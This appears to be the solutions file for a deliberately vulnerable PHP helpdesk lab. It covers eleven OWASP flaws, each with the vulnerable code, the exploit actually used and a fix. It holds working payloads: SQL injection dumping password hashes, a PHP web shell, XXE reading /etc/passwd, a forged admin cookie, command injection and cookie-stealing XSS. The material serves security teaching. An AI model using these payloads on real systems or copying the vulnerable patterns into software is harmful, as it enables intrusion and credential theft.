# HelpDesk — Solutions

Every weakness in this project was built on purpose and has been practically
exploited against the running application. Each entry documents: the
affected file, the OWASP category, a description of the issue, the actual
exploitation steps used, and the secure fix.

---

## 1. SQL Injection
**File:** `www/api/search.php`
**OWASP:** A03:2021 — Injection

### The issue
The search query (`$_GET['q']`) is concatenated directly into the SQL
string instead of using a prepared statement:
```php
$sql = "... WHERE t.subject LIKE '%" . $q . "%'";
```

### Exploitation
```
' UNION SELECT id, username, password, role, NULL FROM users #
```
This dumped every user's username, password hash (MD5), and role directly
from the search box.

### Fix
```php
$stmt = $conn->prepare("... WHERE t.subject LIKE ?");
$stmt->bind_param("s", $likeQ); // $likeQ = "%" . $q . "%"
$stmt->execute();
```

---

## 2. Local File Inclusion (LFI)
**File:** `www/api/lang.php`
**OWASP:** A03:2021 — Injection

### The issue
```php
$file = __DIR__ . "/lang/" . $lang . ".aphp";
include $file;
```
`$lang` comes straight from the user with no validation, allowing path
traversal (`../`).

### Exploitation
Uploaded a web shell with a `.aphp` extension via the attachment upload
(weakness #3), then:
```
?lang=../../uploads/<uniqid>_shell&cmd=id
```
This achieved full remote code execution (`uid=33(www-data)`).

### Fix
```php
$allowed = ["en", "ar"];
if (!in_array($lang, $allowed, true)) {
    $lang = "en";
}
```

---

## 3. Unrestricted File Upload
**File:** `www/api/upload.php`
**OWASP:** A04:2021 — Insecure Design

### The issue
```php
$blocked = ["php", "exe", "sh"];
if (in_array($ext, $blocked)) { ... }
```
A blacklist only, missing every extension PHP can still execute (`.aphp`,
`.phtml`, `.php5`, etc.).

### Exploitation
Uploaded `shell.aphp` containing:
```php
<?php system($_GET["cmd"]); ?>
```
It was accepted, then chained with the LFI to execute it (RCE).

### Fix
```php
$allowed = ["jpg", "jpeg", "png", "pdf"];
if (!in_array($ext, $allowed, true)) { reply(false, "Not allowed"); }
```
Also: store uploaded files outside the web root entirely.

---

## 4. XML External Entity (XXE)
**File:** `www/api/import_ticket.php`
**OWASP:** A05:2021 — Security Misconfiguration

### The issue
```php
$xml = simplexml_load_string($xml_data, "SimpleXMLElement", LIBXML_NOENT);
```
`LIBXML_NOENT` expands entities without disabling external entity
resolution, allowing the server's own files to be read via XML.

### Exploitation
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><subject>&xxe;</subject><message>test</message></root>
```
The response reflected the contents of `/etc/passwd` inside the subject
field.

### Fix
```php
libxml_disable_entity_loader(true); // legacy PHP
$xml = simplexml_load_string($xml_data, "SimpleXMLElement", 0); // no LIBXML_NOENT
```
Or simply drop `LIBXML_NOENT` entirely and add `LIBXML_NONET`.

---

## 5. Insecure Deserialization (remember_me)
**Files:** `www/api/login.php` (write), `www/api/me.php` (read)
**OWASP:** A08:2021 — Software and Data Integrity Failures

### The issue
```php
// login.php
setcookie("remember_me", serialize($data), ...);

// me.php
$data = unserialize($_COOKIE['remember_me']);
```
The cookie is plain, user-editable text, and `unserialize()` blindly
trusts whatever array the client sends.

### Exploitation
Forged a cookie with no login at all:
```
remember_me=a:3:{s:7:"user_id";i:6;s:8:"username";s:5:"admin";s:4:"role";s:5:"admin";}
```
`me.php` accepted it and granted an admin session.

### Fix
Never `serialize`/`unserialize` data sent to the browser. Use JSON plus an
HMAC signature, or a random token bound to a server-side record instead.

---

## 6. Command Injection
**File:** `www/api/export.php`
**OWASP:** A03:2021 — Injection

### The issue
```php
$cmd = "zip -j exports/ticket_" . $id . ".zip/uploads/*";
$output = shell_exec($cmd);
```
`$id` is concatenated directly into a shell command.

### Exploitation
```
id=1; id
```
(or `` `id` `` / `$(id)`) executes the system command `id` alongside the
zip command.

### Fix
```php
$cmd = "zip -j " . escapeshellarg("exports/ticket_" . (int)$id . ".zip") . " uploads/*";
```
Better still, avoid `shell_exec` entirely and use a PHP library such as
`ZipArchive`.

---

## 7. Insecure Direct Object Reference (IDOR)
**File:** `www/api/ticket.php`
**OWASP:** A01:2021 — Broken Access Control

### The issue
```php
$stmt = $conn->prepare("SELECT ... FROM tickets t ... WHERE t.id = ?");
```
There is no check that the ticket actually belongs to the current user.

### Exploitation
Changing the `?id=` value in the URL let any logged-in user (even a
customer) open another user's ticket.

### Fix
```php
if ($_SESSION['role'] === 'customer') {
    $sql = "... WHERE t.id = ? AND t.user_id = ?";
    $stmt->bind_param("ii", $id, $_SESSION['user_id']);
} else {
    $sql = "... WHERE t.id = ?";
    $stmt->bind_param("i", $id);
}
```

---

## 8. Stored XSS + Session Hijacking
**File:** reply rendering in `ticket.js`
**OWASP:** A03:2021 — Injection

### The issue
Replies are rendered with `innerHTML` with no sanitization, and the
`PHPSESSID` cookie has no `HttpOnly` flag.

### Exploitation
Posted this as a reply:
```html
<img src=x onerror="new Image().src='api/log_cookie.php?c='+document.cookie">
```
When staff opened the ticket, their cookie was stolen and reused in a
fresh private window to open `admin_users.html` with zero login.

### Fix
1. Render replies with `textContent` instead of `innerHTML`.
2. Enable `HttpOnly` and `Secure` on the session cookie:
```php
session_set_cookie_params(["httponly" => true, "secure" => true, "samesite" => "Strict"]);
```

---

## 9. Type Juggling (Loose Comparison)
**File:** `www/api/reset.php`
**OWASP:** A07:2021 — Identification and Authentication Failures

### The issue
```php
if ($row['token'] == $token) { ... }
```
`==` converts strings that look like scientific notation (e.g.
`"0e123..."`) into numbers, so two completely different "magic hash"
strings compare as equal.

### Exploitation
Inserted a token `0e123456789` for the admin account, then submitted
`0e987654321` as the reset token — both compared equal, and the admin's
password was changed without ever knowing the real token.

### Fix
```php
if (hash_equals($row['token'], $token)) { ... }
```
Or at minimum a strict `===` comparison.

---

## 10. Mass Assignment
**File:** `www/api/profile.php`
**OWASP:** A04:2021 — Insecure Design

### The issue
```php
$allowed = ["full_name", "email", "role"];
```
`role` is included among the fields a user is allowed to update, even
though the UI never exposes a way to change it.

### Exploitation
```js
fetch('api/profile.php', {
  method: 'POST',
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: 'full_name=sara&email=sara@helpdesk.local&role=admin'
});
```
A customer account promoted itself to admin.

### Fix
```php
$allowed = ["full_name", "email"]; // drop role entirely
```

---

## 11. Broken Access Control / Privilege Escalation
**File:** `www/api/update_role.php`
**OWASP:** A01:2021 — Broken Access Control

### The issue
```php
if (!isset($_SESSION['user_id']) || $_SESSION['role'] === 'customer') {
    reply(false, "Not authorized");
}
```
This only excludes customers — it never checks that the current role is
actually `admin`.

### Exploitation
An agent account promoted itself to admin through the user management
page.

### Fix
```php
if (!isset($_SESSION['user_id']) || $_SESSION['role'] !== 'admin') {
    reply(false, "Not authorized");
}
```

---

## Additional notes
- Passwords are hashed with **MD5** (weak, quickly crackable) — fix with
  `password_hash()` / `password_verify()`.
- PHP errors are exposed in responses (stack traces, file paths, raw SQL)
  — fix with `display_errors = Off` in production, logging errors
  server-side instead.